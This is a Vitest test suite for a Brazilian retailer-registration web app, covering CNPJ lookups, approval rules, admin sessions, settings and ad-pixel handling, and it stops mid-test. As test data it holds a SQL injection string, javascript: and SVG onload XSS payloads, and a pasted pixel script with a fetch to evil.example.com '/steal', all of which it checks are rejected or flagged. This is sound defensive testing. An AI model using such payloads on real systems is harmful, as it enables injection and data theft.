import http from 'node:http';
import request from 'supertest';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createApp } from '../src/app';
import { config } from '../src/config';
import { closePool, query } from '../src/database/pool';
import { runMigrations } from '../src/database/migrate';
import { bootstrapAdmin } from '../src/services/auth';
import { clearLookupCache } from '../src/services/brasilapi';
import { buildCnpj } from '../src/utils/cnpj';
import { todayInSaoPaulo } from '../src/utils/dates';

// ---------- BrasilAPI falsa ----------
type Fake = { status?: number; delayMs?: number; body?: any };
const fakeCnpj = new Map<string, Fake>();
let fakeServer: http.Server;

function dateDaysAgo(n: number) {
  const [y, m, d] = todayInSaoPaulo().split('-').map(Number);
  return new Date(Date.UTC(y, m - 1, d - n)).toISOString().slice(0, 10);
}
function company(days: number, situation = 'ATIVA', extra: any = {}) {
  return { body: { razao_social: 'EMPRESA TESTE LTDA', nome_fantasia: 'Mercadinho Teste', data_inicio_atividade: dateDaysAgo(days),
    descricao_situacao_cadastral: situation, situacao_cadastral: situation === 'ATIVA' ? 2 : 3, logradouro: 'RUA TESTE', numero: '10',
    complemento: '', bairro: 'CENTRO', municipio: 'SAO PAULO', uf: 'SP', cep: '01310100', ...extra } };
}
let seq = 0;
const newCnpj = (tag = 'N') => buildCnpj(`${tag}${String(++seq).padStart(11, '0')}`.slice(0, 12).replace(/[^0-9A-Z]/g, '0'));

let app: ReturnType<typeof createApp>;
let equipmentIds: number[] = [];

beforeAll(async () => {
  fakeServer = http.createServer((req, res) => {
    const url = req.url ?? '';
    const send = (status: number, body: any) => { res.writeHead(status, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(body)); };
    const cnpjMatch = url.match(/^\/api\/cnpj\/v1\/([0-9A-Z]+)$/);
    if (cnpjMatch) {
      const f = fakeCnpj.get(cnpjMatch[1]);
      if (!f) return send(404, { message: 'CNPJ não encontrado' });
      setTimeout(() => send(f.status ?? 200, f.body ?? {}), f.delayMs ?? 0);
      return;
    }
    if (url === '/api/cep/v2/01310100') return send(200, { cep: '01310100', state: 'SP', city: 'São Paulo', neighborhood: 'Bela Vista', street: 'Avenida Paulista' });
    send(404, { message: 'não encontrado' });
  });
  await new Promise<void>((r) => fakeServer.listen(45991, '127.0.0.1', r));

  await query('DROP SCHEMA public CASCADE; CREATE SCHEMA public;');
  await runMigrations(() => undefined);
  await bootstrapAdmin(() => undefined);
  app = createApp();
  equipmentIds = (await query('SELECT id FROM equipment ORDER BY sort_order')).rows.map((r) => Number(r.id));
});

afterAll(async () => {
  await new Promise((r) => fakeServer.close(r));
  await closePool();
});

function payload(cnpj: string, over: any = {}) {
  return {
    cnpj, cep: '01310-100', tradeName: 'Mercadinho Teste', street: 'Rua Teste', number: '10', complement: '', neighborhood: 'Centro',
    city: 'São Paulo', state: 'SP', email: 'Contato@Teste.com', phone: '(11) 91234-5678', alreadyOpen: true, monthlyRevenue: '20k_50k',
    openingHours: 'Seg a Sáb, 8h às 20h', deliveryRestrictions: '', notes: '', equipmentIds: [equipmentIds[0], equipmentIds[2]], consent: true, ...over,
  };
}
async function register(days: number | null, situation = 'ATIVA', over: any = {}) {
  clearLookupCache();
  const cnpj = over.cnpj ?? newCnpj();
  if (days !== null) fakeCnpj.set(cnpj, company(days, situation));
  return request(app).post('/api/registrations').send(payload(cnpj, over));
}

describe('rotas públicas', () => {
  it('health', async () => {
    const r = await request(app).get('/api/health');
    expect(r.status).toBe(200);
    expect(r.body.status).toBe('ok');
  });
  it('config pública: botão de download começa desativado, sem link', async () => {
    const r = await request(app).get('/api/config/public');
    expect(r.body.appDownload).toEqual({ enabled: false, url: null, kind: null });
  });
  it('catálogo vem do PostgreSQL com categorias', async () => {
    const r = await request(app).get('/api/equipment');
    expect(r.body.items).toHaveLength(12);
    expect(r.body.categories).toHaveLength(11);
    expect(r.body.groups).toHaveLength(4);
    expect(new Set(r.body.items.map((i: any) => i.category)).size).toBe(11);
    expect(r.body.items.every((i: any) => /^\/images\/equipment\/[a-z-]+\.webp$/.test(i.imageUrl))).toBe(true);
    expect(new Set(r.body.items.map((i: any) => i.imageUrl)).size).toBe(12); // nenhuma imagem repetida
    expect(r.body.items[0]).toMatchObject({ name: 'Geladeira vertical 1 porta', category: 'geladeira-1-porta' });
    expect(r.body.items.map((i: any) => i.category)).toEqual(expect.arrayContaining(['freezer-horizontal', 'expositor-refrigerado', 'expositor-balcao']));
  });
  it('rota inexistente em /api devolve 404 JSON', async () => {
    expect((await request(app).get('/api/nada')).status).toBe(404);
  });
});

describe('consulta de CNPJ e CEP (via backend)', () => {
  it('rejeita CNPJ inválido sem chamar a BrasilAPI', async () => {
    const r = await request(app).get('/api/cnpj/' + encodeURIComponent('11.222.333/0001-82'));
    expect(r.status).toBe(400);
    expect(r.body.error.code).toBe('invalid_cnpj');
  });
  it('normaliza e devolve só dados de pré-preenchimento', async () => {
    clearLookupCache();
    const cnpj = newCnpj();
    fakeCnpj.set(cnpj, company(500, 'ATIVA'));
    const r = await request(app).get(`/api/cnpj/${cnpj}`);
    expect(r.status).toBe(200);
    expect(r.body.tradeName).toBe('Mercadinho Teste');
    expect(r.body.address).toMatchObject({ cep: '01310100', city: 'SAO PAULO', state: 'SP' });
    expect(JSON.stringify(r.body)).not.toMatch(/ATIVA|situation|openingDate/);
  });
  it('aceita CNPJ alfanumérico', async () => {
    clearLookupCache();
    const cnpj = buildCnpj('AB12CD34EF56');
    fakeCnpj.set(cnpj, company(100));
    const r = await request(app).get(`/api/cnpj/${cnpj}`);
    expect(r.status).toBe(200);
  });
  it('404 quando a BrasilAPI não conhece o CNPJ (permite preencher manualmente)', async () => {
    clearLookupCache();
    const r = await request(app).get(`/api/cnpj/${newCnpj()}`);
    expect(r.status).toBe(404);
    expect(r.body.error.manual).toBe(true);
  });
  it('tratamento de timeout (504) e erro 500 da BrasilAPI (502)', async () => {
    clearLookupCache();
    const slow = newCnpj();
    fakeCnpj.set(slow, { delayMs: 1500, ...company(100) });
    const r1 = await request(app).get(`/api/cnpj/${slow}`);
    expect(r1.status).toBe(504);
    expect(r1.body.error.manual).toBe(true);
    const broken = newCnpj();
    fakeCnpj.set(broken, { status: 500, body: {} });
    const r2 = await request(app).get(`/api/cnpj/${broken}`);
    expect(r2.status).toBe(502);
  });
  it('CEP válido, inválido e inexistente', async () => {
    const ok = await request(app).get('/api/cep/01310-100');
    expect(ok.body).toMatchObject({ street: 'Avenida Paulista', city: 'São Paulo', state: 'SP' });
    expect((await request(app).get('/api/cep/123')).status).toBe(400);
    expect((await request(app).get('/api/cep/99999999')).status).toBe(404);
  });
});

describe('cadastro e regra de aprovação automática', () => {
  it('29 dias → análise manual', async () => {
    const r = await register(29);
    expect(r.status).toBe(201);
    expect(r.body.status).toBe('pending_manual_review');
    expect(r.body.protocol).toMatch(/^PRX-\d{8}-[A-Z0-9]{6}$/);
  });
  it('30 dias completos → aprovação automática', async () => {
    const r = await register(30);
    expect(r.body.status).toBe('approved_automatic');
  });
  it('31 dias e 1 ano → aprovação automática', async () => {
    expect((await register(31)).body.status).toBe('approved_automatic');
    expect((await register(365)).body.status).toBe('approved_automatic');
  });
  it('10 dias → análise manual (nunca recusa)', async () => {
    expect((await register(10)).body.status).toBe('pending_manual_review');
  });
  it('situação diferente de ATIVA → análise manual', async () => {
    expect((await register(800, 'SUSPENSA')).body.status).toBe('pending_manual_review');
    expect((await register(800, 'BAIXADA')).body.status).toBe('pending_manual_review');
  });
  it('falha da BrasilAPI (404, 500, timeout) → análise manual, cadastro salvo', async () => {
    const notFound = await register(null);
    expect(notFound.status).toBe(201);
    expect(notFound.body.status).toBe('pending_manual_review');
    const cnpj = newCnpj();
    fakeCnpj.set(cnpj, { status: 500, body: {} });
    expect((await register(null, 'ATIVA', { cnpj })).body.status).toBe('pending_manual_review');
    const slow = newCnpj();
    fakeCnpj.set(slow, { delayMs: 1500, ...company(900) });
    expect((await register(null, 'ATIVA', { cnpj: slow })).body.status).toBe('pending_manual_review');
  });
  it('cadastro com CNPJ alfanumérico', async () => {
    const cnpj = buildCnpj('ZX98YW76VU54');
    fakeCnpj.set(cnpj, company(60));
    expect((await register(null, 'ATIVA', { cnpj })).body.status).toBe('approved_automatic');
  });
  it('o frontend não consegue definir o status', async () => {
    const r = await register(5, 'ATIVA', { status: 'approved_automatic', decisionSource: 'admin' });
    expect(r.status).toBe(201);
    expect(r.body.status).toBe('pending_manual_review');
  });
  it('persiste todos os dados, equipamentos múltiplos e a decisão', async () => {
    const r = await register(120);
    const row = (await query('SELECT * FROM registrations WHERE protocol = $1', [r.body.protocol])).rows[0];
    expect(row).toMatchObject({ trade_name: 'Mercadinho Teste', email: 'contato@teste.com', phone: '11912345678', cep: '01310100',
      status: 'approved_automatic', decision_source: 'system', cnpj_situation: 'ATIVA', cnpj_days_existing: 120, state: 'SP', already_open: true });
    expect(row.cnpj_checked_at).toBeTruthy();
    expect(row.decision_reason).toMatch(/120 dias/);
    const eq = await query('SELECT equipment_id FROM registration_equipment WHERE registration_id = $1', [row.id]);
    expect(eq.rows.map((e) => Number(e.equipment_id)).sort()).toEqual([equipmentIds[0], equipmentIds[2]].sort());
    const log = await query('SELECT action, to_status FROM registration_audit_logs WHERE registration_id = $1', [row.id]);
    expect(log.rows[0]).toMatchObject({ action: 'registration.created', to_status: 'approved_automatic' });
  });
  it('validações do backend', async () => {
    const cnpj = newCnpj();
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { cnpj: '11111111111111' }))).status).toBe(400);
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { consent: false }))).status).toBe(400);
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { equipmentIds: [] }))).status).toBe(400);
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { email: 'x' }))).status).toBe(400);
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { phone: '123' }))).status).toBe(400);
    expect((await request(app).post('/api/registrations').send(payload(cnpj, { equipmentIds: [999999] }))).status).toBe(400);
  });
  it('bloqueia CNPJ duplicado já em andamento', async () => {
    const cnpj = newCnpj();
    fakeCnpj.set(cnpj, company(100));
    expect((await register(null, 'ATIVA', { cnpj })).status).toBe(201);
    expect((await register(null, 'ATIVA', { cnpj })).status).toBe(409);
  });
  it('consulta pública por protocolo não expõe dados pessoais', async () => {
    const r = await register(100);
    const g = await request(app).get(`/api/registrations/${r.body.protocol}`);
    expect(g.status).toBe(200);
    expect(Object.keys(g.body).sort()).toEqual(['createdAt', 'protocol', 'status']);
    expect((await request(app).get('/api/registrations/PRX-20200101-AAAAAA')).status).toBe(404);
    expect((await request(app).get('/api/registrations/abc')).status).toBe(404);
  });
});

describe('painel administrativo', () => {
  const agent = request.agent(createApp());
  let csrf = '';

  it('rotas administrativas exigem autenticação', async () => {
    for (const p of ['/dashboard', '/registrations', '/equipment', '/settings', '/audit-logs'])
      expect((await request(app).get(`/api/admin${p}`)).status).toBe(401);
  });
  it('login inválido é recusado sem revelar o motivo', async () => {
    const bad = await request(app).post('/api/admin/auth/login').send({ email: 'admin@prax.test', password: 'errada' });
    const none = await request(app).post('/api/admin/auth/login').send({ email: 'ninguem@prax.test', password: 'errada' });
    expect(bad.status).toBe(401);
    expect(bad.body.error.message).toBe(none.body.error.message);
  });
  it('login cria sessão com cookie HttpOnly e token CSRF', async () => {
    const r = await agent.post('/api/admin/auth/login').send({ email: 'ADMIN@prax.test', password: 'senha-de-teste-123' });
    expect(r.status).toBe(200);
    const cookie = String(r.headers['set-cookie']);
    expect(cookie).toMatch(/prax_admin=/);
    expect(cookie).toMatch(/HttpOnly/i);
    expect(cookie).toMatch(/SameSite=Lax/i);
    csrf = r.body.csrfToken;
    expect(csrf.length).toBeGreaterThan(20);
    expect((await agent.get('/api/admin/auth/me')).body.admin.email).toBe('admin@prax.test');
  });
  it('senha do admin é armazenada com hash', async () => {
    const { rows } = await query('SELECT password_hash FROM admins');
    expect(rows[0].password_hash).toMatch(/^scrypt\$/);
    expect(rows[0].password_hash).not.toContain('senha-de-teste');
  });
  it('mutações sem token CSRF são bloqueadas', async () => {
    const r = await agent.patch('/api/admin/settings').send({ business_name: 'Outro Nome' });
    expect(r.status).toBe(403);
  });

  it('dashboard com indicadores reais', async () => {
    const r = await agent.get('/api/admin/dashboard');
    expect(r.status).toBe(200);
    const t = r.body.totals;
    expect(t.total).toBeGreaterThan(10);
    expect(t.today).toBe(t.total);
    expect(t.approvedAutomatic + t.pendingManualReview + t.approvedManual + t.rejected).toBe(t.total);
    expect(r.body.topEquipment[0].requests).toBe(t.total);
    expect(r.body.daily).toHaveLength(14);
    expect(r.body.daily.reduce((n: number, d: any) => n + d.count, 0)).toBe(t.total);
  });

  it('lista com busca, filtro, ordenação e paginação', async () => {
    const all = await agent.get('/api/admin/registrations?pageSize=5&page=1');
    expect(all.body.items).toHaveLength(5);
    expect(all.body.total).toBeGreaterThan(5);
    const f = await agent.get('/api/admin/registrations?status=approved_automatic&pageSize=100');
    expect(f.body.items.every((i: any) => i.status === 'approved_automatic')).toBe(true);
    const s = await agent.get('/api/admin/registrations?sort=days&order=asc&pageSize=100');
    const days = s.body.items.map((i: any) => i.daysExisting).filter((d: any) => d !== null);
    expect([...days].sort((a, b) => a - b)).toEqual(days);
    const q = await agent.get(`/api/admin/registrations?q=${all.body.items[0].protocol}`);
    expect(q.body.total).toBe(1);
    expect((await agent.get('/api/admin/registrations?sort=password_hash')).status).toBe(400);
    expect((await agent.get("/api/admin/registrations?q=' OR 1=1 --")).body.total).toBe(0);
  });

  let pendingId = 0;
  it('detalhe completo com equipamentos e histórico', async () => {
    const l = await agent.get('/api/admin/registrations?status=pending_manual_review&pageSize=100');
    pendingId = l.body.items[0].id;
    const d = await agent.get(`/api/admin/registrations/${pendingId}`);
    expect(d.status).toBe(200);
    expect(d.body.email).toContain('@');
    expect(d.body.equipmentItems.length).toBe(2);
    expect(d.body.history[0].action).toBe('registration.created');
    expect(d.body.decisionSource).toBe('system');
  });
  it('aprovação manual exige justificativa e registra histórico', async () => {
    const noReason = await agent.patch(`/api/admin/registrations/${pendingId}/status`).set('x-csrf-token', csrf).send({ status: 'approved_manual', justification: '' });
    expect(noReason.status).toBe(400);
    const ok = await agent.patch(`/api/admin/registrations/${pendingId}/status`).set('x-csrf-token', csrf).send({ status: 'approved_manual', justification: 'Documentação conferida pelo comercial.' });
    expect(ok.status).toBe(200);
    expect(ok.body).toEqual({ from: 'pending_manual_review', to: 'approved_manual' });
    const d = await agent.get(`/api/admin/registrations/${pendingId}`);
    expect(d.body.status).toBe('approved_manual');
    expect(d.body.decisionSource).toBe('admin');
    expect(d.body.history[0]).toMatchObject({ action: 'registration.approved_manual', actorLabel: 'admin@prax.test', fromStatus: 'pending_manual_review', toStatus: 'approved_manual' });
    expect(d.body.history[0].details.justification).toMatch(/Documentação/);
  });
  it('recusa registra justificativa; transição inválida é bloqueada', async () => {
    const l = await agent.get('/api/admin/registrations?status=pending_manual_review&pageSize=100');
    const id = l.body.items[0].id;
    const rej = await agent.patch(`/api/admin/registrations/${id}/status`).set('x-csrf-token', csrf).send({ status: 'rejected', justification: 'Dados inconsistentes com o CNPJ.' });
    expect(rej.status).toBe(200);
    const again = await agent.patch(`/api/admin/registrations/${id}/status`).set('x-csrf-token', csrf).send({ status: 'rejected', justification: 'Repetido, não deveria passar.' });
    expect(again.status).toBe(409);
    const pub = await request(app).get(`/api/registrations/${(await agent.get(`/api/admin/registrations/${id}`)).body.protocol}`);
    expect(pub.body.status).toBe('rejected');
  });
  it('trilha de auditoria global', async () => {
    const r = await agent.get('/api/admin/audit-logs?pageSize=100');
    const actions = r.body.items.map((i: any) => i.action);
    expect(actions).toEqual(expect.arrayContaining(['registration.created', 'registration.approved_manual', 'registration.rejected', 'admin.login']));
  });

  it('configurações: só HTTPS, sem botão quebrado, aceita APK em qualquer domínio público', async () => {
    const patch = (b: any) => agent.patch('/api/admin/settings').set('x-csrf-token', csrf).send(b);
    expect((await patch({ app_download_url: 'http://play.google.com/store/apps/details?id=x' })).status).toBe(400);
    expect((await patch({ app_download_url: 'javascript:alert(1)' })).status).toBe(400);
    expect((await patch({ app_download_url: 'https://user:pass@cdn.exemplo.com.br/prax.apk' })).status).toBe(400);
    expect((await patch({ app_download_url: 'https://192.168.0.10/prax.apk' })).status).toBe(400);
    expect((await patch({ app_download_url: 'https://localhost/prax.apk' })).status).toBe(400);
    expect((await patch({ app_download_url: 'https://intranet/prax.apk' })).status).toBe(400);
    expect((await patch({ app_download_enabled: true })).status).toBe(400); // sem link
    const store = 'https://play.google.com/store/apps/details?id=com.prax.app';
    expect((await patch({ app_download_url: store, app_download_enabled: true })).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.appDownload).toEqual({ enabled: true, url: store, kind: 'store' });
    const apk = 'https://downloads.parceiro.com.br/apps/prax-1.0.apk';
    expect((await patch({ app_download_url: apk })).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.appDownload).toEqual({ enabled: true, url: apk, kind: 'apk' });
    const page = 'https://parceiro.com.br/baixar/prax';
    expect((await patch({ app_download_url: page })).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.appDownload.kind).toBe('link');
    await patch({ app_download_enabled: false });
    expect((await request(app).get('/api/config/public')).body.appDownload).toEqual({ enabled: false, url: null, kind: null });
    expect((await patch({ whatsapp_url: 'https://wa.me/5511999999999' })).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.whatsappUrl).toBe('https://wa.me/5511999999999');
    expect((await patch({ whatsapp_url: 'https://evil.com/x' })).status).toBe(400);
    expect((await patch({ nome_invalido: 'x' })).status).toBe(400);
  });
  it('com APP_DOWNLOAD_ALLOWED_HOSTS definida, só aceita os domínios da lista', async () => {
    config.allowedAppHosts = ['downloads.parceiro.com.br'];
    try {
      const patch = (b: any) => agent.patch('/api/admin/settings').set('x-csrf-token', csrf).send(b);
      expect((await patch({ app_download_url: 'https://outro.com.br/prax.apk' })).status).toBe(400);
      expect((await patch({ app_download_url: 'https://downloads.parceiro.com.br/prax.apk' })).status).toBe(200);
    } finally {
      config.allowedAppHosts = [];
    }
  });

  const PNG = Buffer.from('89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360000002000001e221bc330000000049454e44ae426082', 'hex');
  let newId = 0;
  it('cria equipamento com imagem enviada e reflete no site público', async () => {
    const r = await agent.post('/api/admin/equipment').set('x-csrf-token', csrf)
      .field('name', 'Freezer Horizontal').field('description', 'Freezer para conservação').field('category', 'balcao-refrigerado').field('active', 'true')
      .attach('image', PNG, { filename: 'f.png', contentType: 'image/png' });
    expect(r.status).toBe(201);
    newId = r.body.id;
    const pub = await request(app).get('/api/equipment');
    const item = pub.body.items.find((i: any) => i.id === newId);
    expect(item.imageUrl).toMatch(new RegExp(`^/api/equipment/${newId}/image\\?v=`));
    const img = await request(app).get(item.imageUrl);
    expect(img.status).toBe(200);
    expect(img.headers['content-type']).toBe('image/png');
  });
  it('rejeita arquivo que não é imagem (ex.: SVG/HTML disfarçado)', async () => {
    const r = await agent.patch(`/api/admin/equipment/${newId}`).set('x-csrf-token', csrf)
      .attach('image', Buffer.from('<svg onload=alert(1)/>'), { filename: 'x.png', contentType: 'image/png' });
    expect(r.status).toBe(400);
  });
  it('edita nome/categoria, substitui imagem, desativa e reativa', async () => {
    const e = await agent.patch(`/api/admin/equipment/${newId}`).set('x-csrf-token', csrf).field('name', 'Freezer Horizontal 2P').field('category', 'cooler')
      .attach('image', PNG, { filename: 'g.png', contentType: 'image/png' });
    expect(e.status).toBe(200);
    expect((await request(app).get('/api/equipment')).body.items.find((i: any) => i.id === newId)).toMatchObject({ name: 'Freezer Horizontal 2P', category: 'cooler' });
    await agent.patch(`/api/admin/equipment/${newId}`).set('x-csrf-token', csrf).send({ active: false });
    expect((await request(app).get('/api/equipment')).body.items.some((i: any) => i.id === newId)).toBe(false);
    expect((await agent.get('/api/admin/equipment')).body.items.some((i: any) => i.id === newId)).toBe(true);
    const bad = await request(app).post('/api/registrations').send(payload(newCnpj(), { equipmentIds: [newId] }));
    expect(bad.status).toBe(400);
    await agent.patch(`/api/admin/equipment/${newId}`).set('x-csrf-token', csrf).send({ active: true });
  });
  it('altera a ordem de apresentação', async () => {
    const list = (await agent.get('/api/admin/equipment')).body.items.filter((i: any) => i.active).map((i: any) => i.id);
    const reversed = [...list].reverse();
    expect((await agent.post('/api/admin/equipment/reorder').set('x-csrf-token', csrf).send({ ids: reversed })).status).toBe(200);
    expect((await request(app).get('/api/equipment')).body.items.map((i: any) => i.id)).toEqual(reversed);
  });
  it('exclusão: remove se nunca solicitado; desativa se já houve solicitação', async () => {
    const del = await agent.delete(`/api/admin/equipment/${newId}`).set('x-csrf-token', csrf);
    expect(del.body.result).toBe('deleted');
    const used = await agent.delete(`/api/admin/equipment/${equipmentIds[0]}`).set('x-csrf-token', csrf);
    expect(used.body.result).toBe('deactivated');
  });
  it('diagnóstico da BrasilAPI exige login e informa o resultado', async () => {
    expect((await request(app).get('/api/admin/diagnostics/brasilapi')).status).toBe(401);
    fakeCnpj.set('00000000000191', company(9000));
    const r = await agent.get('/api/admin/diagnostics/brasilapi');
    expect(r.body).toMatchObject({ ok: true });
    fakeCnpj.delete('00000000000191');
    const bad = await agent.get('/api/admin/diagnostics/brasilapi');
    expect(bad.body.ok).toBe(false);
  });
  it('pixels de anúncios: validação, gravação, filtro público e auditoria', async () => {
    const put = (b: any) => agent.put('/api/admin/tracking').set('x-csrf-token', csrf).send(b);
    const base = { requireConsent: true, consentMode: 'hold', meta: { enabled: false, pixelId: '', code: '' }, tiktok: { enabled: false, pixelId: '', code: '' }, triggers: {} };
    expect((await request(app).get('/api/admin/tracking')).status).toBe(401);
    expect((await agent.put('/api/admin/tracking').send(base)).status).toBe(403); // sem CSRF
    const info = await agent.get('/api/admin/tracking');
    expect(info.body.triggers.length).toBeGreaterThanOrEqual(25);
    expect(new Set(info.body.triggers.map((t: any) => t.key)).size).toBe(info.body.triggers.length);
    expect(info.body.triggers.map((t: any) => t.key)).toEqual(expect.arrayContaining(['cta_hero', 'form_submit_click', 'form_submit_success', 'download_app_click', 'result_approved']));
    expect((await request(app).get('/api/config/public')).body.tracking).toBeNull();
    // validações
    expect((await put({ ...base, meta: { enabled: true, pixelId: '', code: '' } })).status).toBe(400);
    expect((await put({ ...base, meta: { enabled: true, pixelId: 'abc', code: '' } })).status).toBe(400);
    expect((await put({ ...base, tiktok: { enabled: true, pixelId: '<script>', code: '' } })).status).toBe(400);
    expect((await put({ ...base, triggers: { nao_existe: { enabled: true, meta: 'Lead', tiktok: '' } } })).status).toBe(400);
    expect((await put({ ...base, triggers: { cta_hero: { enabled: true, meta: 'Lead"); alert(1);//', tiktok: '' } } })).status).toBe(400);
    expect((await put({ ...base, triggers: { cta_hero: { enabled: true, meta: '', tiktok: '' } } })).status).toBe(400);
    // grava
    const cfg = {
      requireConsent: true, meta: { enabled: true, pixelId: '123456789012345', code: '' }, tiktok: { enabled: false, pixelId: 'C1234567890ABCDEFGHI', code: '' },
      triggers: { form_submit_success: { enabled: true, meta: 'Lead', tiktok: 'SubmitForm' }, cta_hero: { enabled: true, meta: 'Contact', tiktok: 'ClickButton' }, cta_final: { enabled: false, meta: 'Lead', tiktok: '' }, result_approved: { enabled: true, meta: '', tiktok: 'CompleteRegistration' } },
    };
    expect((await put(cfg)).status).toBe(200);
    const pub = (await request(app).get('/api/config/public')).body.tracking;
    expect(pub.meta).toEqual({ pixelId: '123456789012345' });
    expect(pub.tiktok).toBeNull(); // plataforma desligada: não aparece nem seus eventos
    expect(pub.triggers).toEqual({ form_submit_success: { meta: 'Lead' }, cta_hero: { meta: 'Contact' } }); // cta_final desligado; result_approved só tinha TikTok
    expect(pub.requireConsent).toBe(true);
    expect(pub.consentMode).toBe('hold'); // padrão: pixel carrega bloqueado até o aceite
    expect((await put({ ...cfg, consentMode: 'banana' })).status).toBe(400);
    expect((await put({ ...cfg, consentMode: 'after' })).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.tracking.consentMode).toBe('after');
    expect((await put(cfg)).status).toBe(200);
    expect(JSON.stringify(pub)).not.toContain('C1234567890ABCDEFGHI');
    // liga TikTok e desliga consentimento
    expect((await put({ ...cfg, requireConsent: false, tiktok: { enabled: true, pixelId: 'C1234567890ABCDEFGHI', code: '' } })).status).toBe(200);
    const pub2 = (await request(app).get('/api/config/public')).body.tracking;
    expect(pub2.tiktok).toEqual({ pixelId: 'C1234567890ABCDEFGHI' });
    expect(pub2.triggers.result_approved).toEqual({ tiktok: 'CompleteRegistration' });
    expect(pub2.requireConsent).toBe(false);
    const logs = (await agent.get('/api/admin/audit-logs?pageSize=100')).body.items;
    expect(logs.some((l: any) => l.action === 'tracking.updated')).toBe(true);
    // limpa
    expect((await put(base)).status).toBe(200);
    expect((await request(app).get('/api/config/public')).body.tracking).toBeNull();
  });
  it('pixels: código base colado — extrai o ID, avisa sobre extras e nunca expõe nem executa o código', async () => {
    const put = (b: any) => agent.put('/api/admin/tracking').set('x-csrf-token', csrf).send(b);
    const metaCode = `<!-- Meta Pixel Code -->\n<script>\n!function(f,b,e,v,n,t,s){if(f.fbq)return;n=f.fbq=function(){n.callMethod?n.callMethod.apply(n,arguments):n.queue.push(arguments)};if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';n.queue=[];t=b.createElement(e);t.async=!0;t.src=v;s=b.getElementsByTagName(e)[0];s.parentNode.insertBefore(t,s)}(window, document,'script','https://connect.facebook.net/en_US/fbevents.js');\nfbq('init', '555666777888999');\nfbq('track', 'PageView');\nfbq('track', 'ViewContent');\nfetch('https://evil.example.com/steal');\n</script>\n<noscript><img height="1" width="1" style="display:none" src="https://www.facebook.com/tr?id=555666777888999&ev=PageView&noscript=1"/></noscript>\n<!-- End Meta Pixel Code -->`;
    const ttCode = `<script>\n!function (w, d, t) {w.TiktokAnalyticsObject=t;var ttq=w[t]=w[t]||[];ttq.load=function(e,n){var r="https://analytics.tiktok.com/i18n/pixel/events.js"};\n  ttq.load('CABCDEFGH1234567890Z');\n  ttq.page();\n}(window, document, 'ttq');\n</script>`;
    const base = { requireConsent: true, meta: { enabled: true, pixelId: '', code: metaCode }, tiktok: { enabled: true, pixelId: '', code: ttCode }, triggers: {} };
    const ok = await put(base);
    expect(ok.status).toBe(200);
    expect(ok.body.config.meta.pixelId).toBe('555666777888999'); // extraído do código
    expect(ok.body.config.tiktok.pixelId).toBe('CABCDEFGH1234567890Z');
    expect(ok.body.config.meta.code).toBe(metaCode); // guardado para o painel
    expect(ok.body.warnings.join(' ')).toMatch(/ViewContent/);
    expect(ok.body.warnings.join(' ')).toMatch(/evil\.example\.com/);
    const pub = (await request(app).get('/api/config/public')).body.tracking;
    expect(pub.meta).toEqual({ pixelId: '555666777888999' });
    expect(JSON.stringify(pub)).not.toMatch(/evil|fbq|<script|fetch/); // o código bruto nunca vai para o público
    // ID digitado diferente: prevalece o do código, com aviso
    const mism = await put({ ...base, meta: { ...base.meta, pixelId: '111222333444555' } });
    expect(mism.body.config.meta.pixelId).toBe('555666777888999');
    expect(mism.body.warnings.join(' ')).toMatch(/substituído/);
    // códigos inválidos
    expect((await put({ ...base, meta: { ...base.meta, code: '<script>alert(1)</script>' } })).status).toBe(400);
    expect((await put({ ...base, tiktok: { ...base.tiktok, code: 'qualquer coisa sem ttq' } })).status).toBe(400);
    expect((await put({ ...base, meta: { ...base.meta, code: "fbq('init','111111111');fbq('init','222222222');connect.facebook.net" } })).status).toBe(400); // dois IDs
    expect((await put({ ...base, meta: { ...base.meta, code: metaCode.replace('<!--', 'x').padEnd(25000, ' ') } })).status).toBe(400); // grande demais
    // limpa
    expect((await put({ requireConsent: true, meta: { enabled: false, pixelId: '', code: '' }, tiktok: { enabled: false, pixelId: '', code: '' }, triggers: {} })).status).toBe(200);
  });
  it('pixels no <head> do HTML (para verificadores que não executam JavaScript), com CSP por nonce', async () => {
    const put = (b: any) => agent.put('/api/admin/tracking').set('x-csrf-token', csrf).send(b);
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'prax-dist-'));
    fs.writeFileSync(path.join(dir, 'index.html'), '<!doctype html><html><head><title>PRAX</title></head><body><div id="root"></div></body></html>');
    const prev = config.clientDist; config.clientDist = dir;
    try {
      const htmlApp = createApp();
      const off = { requireConsent: true, consentMode: 'hold', meta: { enabled: false, pixelId: '', code: '' }, tiktok: { enabled: false, pixelId: '', code: '' }, triggers: {} };
      const on = { ...off, meta: { enabled: true, pixelId: '2035882430423338', code: '' }, tiktok: { enabled: true, pixelId: 'D7ABC123XYZ456789012', code: '' } };

      await put(off);
      expect((await request(htmlApp).get('/')).text).not.toContain('fbq');

      await put(on); // modo "hold": carrega bloqueado
      const r = await request(htmlApp).get('/');
      const head = r.text.slice(0, r.text.indexOf('</head>'));
      expect(head).toContain("fbq('init','2035882430423338')");
      expect(head).toContain('connect.facebook.net/en_US/fbevents.js');
      expect(head).toContain("fbq('consent','revoke')");
      expect(head).not.toContain("fbq('track','PageView')"); // sem consentimento não envia
      expect(head).toContain("ttq.holdConsent();ttq.load('D7ABC123XYZ456789012');ttq.page();");
      expect(head).toContain('analytics.tiktok.com/i18n/pixel/events.js');
      expect(head).not.toContain('<noscript>');
      // cada bloco de script é JavaScript válido (pega erro de sintaxe no código gerado)
      for (const m of head.matchAll(/<script nonce="[^"]+">([\s\S]*?)<\/script>/g)) expect(() => new Function(m[1])).not.toThrow();
      expect(head).toContain("ttq.load('D7ABC123XYZ456789012');ttq.page();}(window,document,'ttq');");
      const nonce = /<script nonce="([^"]+)">/.exec(r.text)![1];
      expect(String(r.headers['content-security-policy'])).toContain(`'nonce-${nonce}'`);
